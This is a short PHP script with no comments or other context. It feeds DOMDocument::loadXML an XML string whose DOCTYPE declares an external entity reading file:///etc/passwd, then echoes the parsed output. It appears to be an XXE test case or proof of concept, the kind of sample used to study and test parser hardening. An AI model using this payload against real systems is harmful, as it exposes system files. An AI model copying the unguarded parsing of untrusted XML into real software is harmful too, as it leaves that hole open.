<?php
$xmlInput = '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>';

$doc = new DOMDocument();
$doc->loadXML($xmlInput);

echo $doc->saveXML();
?>

